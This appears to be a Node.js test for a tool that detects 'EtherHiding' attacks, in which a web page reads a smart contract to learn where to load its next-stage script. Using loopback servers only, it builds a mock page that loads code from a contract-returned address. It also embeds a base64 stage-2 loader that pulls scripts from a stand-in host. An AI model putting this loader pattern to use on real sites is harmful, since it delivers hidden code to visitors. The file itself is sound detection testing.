'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// What a contract read returned, as a fact of the case. On 24 live EtherHiding sites the read was reported and its result
// was only "in the HTTP view": the address of the next stage (one contract gave https://browse-gh-codes.beer to two sites), or the
// loader script itself in base64. The page here asks a "node" on another loopback address (127.0.0.2) for two contract values with
// eth_call: the first answers an ABI string holding the address of a third host (127.0.0.3), from which the page then loads a
// script; the second answers an ABI string that is base64 of script source, which the page does not run.
// Expected: a contract-read-result event for each (kind address with the address; kind script with its layers and beginning), the
// observations "Smart contract returned an address ..." (high: a script was then asked of it) and "Smart contract returned script
// source"; the case verifies. Loopback only: nothing is fetched from a real chain.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const root = path.join(__dirname, '..'); const NL = String.fromCharCode(10);
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const abi = (text) => { const b = Buffer.from(text); return '0x' + (32).toString(16).padStart(64, '0') + b.length.toString(16).padStart(64, '0') + b.toString('hex').padEnd(Math.ceil(b.length / 32) * 64, '0'); };
const LOADER = ';(function () {\n  try {\n    if (window.__STAGE2_LOADER_STARTED__) return; window.__STAGE2_LOADER_STARTED__ = true;\n    var s = document.createElement("script"); s.src = "https://next.stage.invalid/a.js"; document.head.appendChild(s);\n    function go() { return fetch("https://next.stage.invalid/b").then(function (r) { return r.text(); }); }\n    var done = function () { return document.title; }; window.addEventListener("load", function () { return go(); });\n  } catch (e) {}\n})();';
const stage = http.createServer((q, s) => { s.setHeader('content-type', 'application/javascript'); s.end('window.__stage2 = "loaded";'); });
stage.listen(0, '127.0.0.3', () => { const STAGE = 'http://127.0.0.3:' + stage.address().port;
  const node = http.createServer((q, s) => { s.setHeader('access-control-allow-origin', '*'); s.setHeader('access-control-allow-headers', 'content-type'); if (q.method === 'OPTIONS') { s.statusCode = 204; return s.end(); } const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { let m = {}; try { m = JSON.parse(Buffer.concat(b).toString()); } catch (_) { m = {}; } s.setHeader('content-type', 'application/json'); s.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: m.id === 1 ? abi(STAGE) : abi(Buffer.from(LOADER).toString('base64')) })); }); });
  node.listen(0, '127.0.0.2', () => { const NODE = 'http://127.0.0.2:' + node.address().port;
    const PAGE = '<!doctype html><html><head><title>Shop</title></head><body><h1>Shop</h1><p>An ordinary page.</p><script>' + NL + 'function call(id, data) { return fetch("' + NODE + '/", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", id: id, method: "eth_call", params: [{ to: "0xb6bc9e1d0b' + '00'.repeat(15) + '", data: data }, "latest"] }) }).then(function (r) { return r.json(); }); }' + NL
      + 'function str(hex) { var h = hex.slice(2); var len = parseInt(h.slice(64, 128), 16); var out = ""; for (var i = 0; i < len; i++) out += String.fromCharCode(parseInt(h.substr(128 + i * 2, 2), 16)); return out; }' + NL
      + 'call(1, "0xb68d1809").then(function (a) { var s = document.createElement("script"); s.src = str(a.result) + "/embed.js"; document.head.appendChild(s); return call(2, "0x6d4ce63c"); }).then(function (b) { window.__held = str(b.result).length; });' + NL + '</script></body></html>';
    const srv = http.createServer((q, s) => { s.setHeader('content-type', 'text/html'); s.end(PAGE); });
    srv.listen(0, '127.0.0.1', () => {
      const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'contract-result-test', url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_DOWNLOADS: 'block', FWR_LURE_LOAD_MS: '7000' };
      const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
      child.on('exit', (code) => { srv.close(); node.close(); stage.close(); (async () => { try {
        assert.equal(code, 0, log.slice(-1500)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written'); const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]);
        const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split(NL).filter(Boolean).map(JSON.parse); ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const byId = new Map(ev.map((e) => [e.event_id, e]));
        const cr = ev.filter((e) => e.type === 'contract-read-result'); const a = cr.find((e) => e.kind === 'address'); const s = cr.find((e) => e.kind === 'script');
        assert.ok(a && a.addresses.length === 1 && a.addresses[0] === STAGE && a.rpc_host === '127.0.0.2' && a.artifact_id && a.derived === true, 'the address the contract returned is journaled: ' + JSON.stringify(cr.map((e) => [e.kind, e.addresses, e.rpc_host])));
        assert.ok(s && s.layers.join() === 'ABI string,base64' && s.decoded_length === LOADER.length && s.preview.indexOf(';(function () {') === 0 && s.preview.length <= 300, 'and the script it returned, by its beginning: ' + JSON.stringify(s && [s.layers, s.decoded_length, String(s.preview).slice(0, 40)]));
        assert.ok(ev.some((e) => e.type === 'network-request' && String(e.url).indexOf(STAGE + '/embed.js') === 0), 'the page asked the returned address for a script');
        const M = require('../lib/case-model'); const mod = M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }); const es = mod.events || ev; const obs = M.deriveObservations(mod, es, M.extractIndicators(mod, es));
        const oa = obs.find((o) => o.id === 'contract-read-returned-address'); assert.ok(oa && oa.weight === 'high' && oa.title === 'Smart contract returned an address: ' + STAGE && /127\.0\.0\.3: 1 request to it followed, 1 of them for a script or a document/.test(oa.detail), 'the observation names the address and what was asked of it: ' + JSON.stringify(oa && [oa.weight, oa.title, oa.detail]));
        const os = obs.find((o) => o.id === 'contract-read-returned-script'); assert.ok(os && os.weight === 'high' && /not whether the page ran it/.test(os.detail), 'and the script: ' + JSON.stringify(os && [os.weight, os.title]));
        assert.ok(obs.some((o) => o.id === 'contract-read-eth-call'), 'the read itself is reported as before');
        const v = await verifyCase(dir); assert.equal(v.valid, true, 'the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 400));
        console.log(JSON.stringify({ ok: true, test: 'what a contract read returned: an address the page then loads a script from, and script source', results: cr.length }));
      } catch (e) { console.error(e && e.stack || e); process.exitCode = 1; } })(); });
    }); }); });
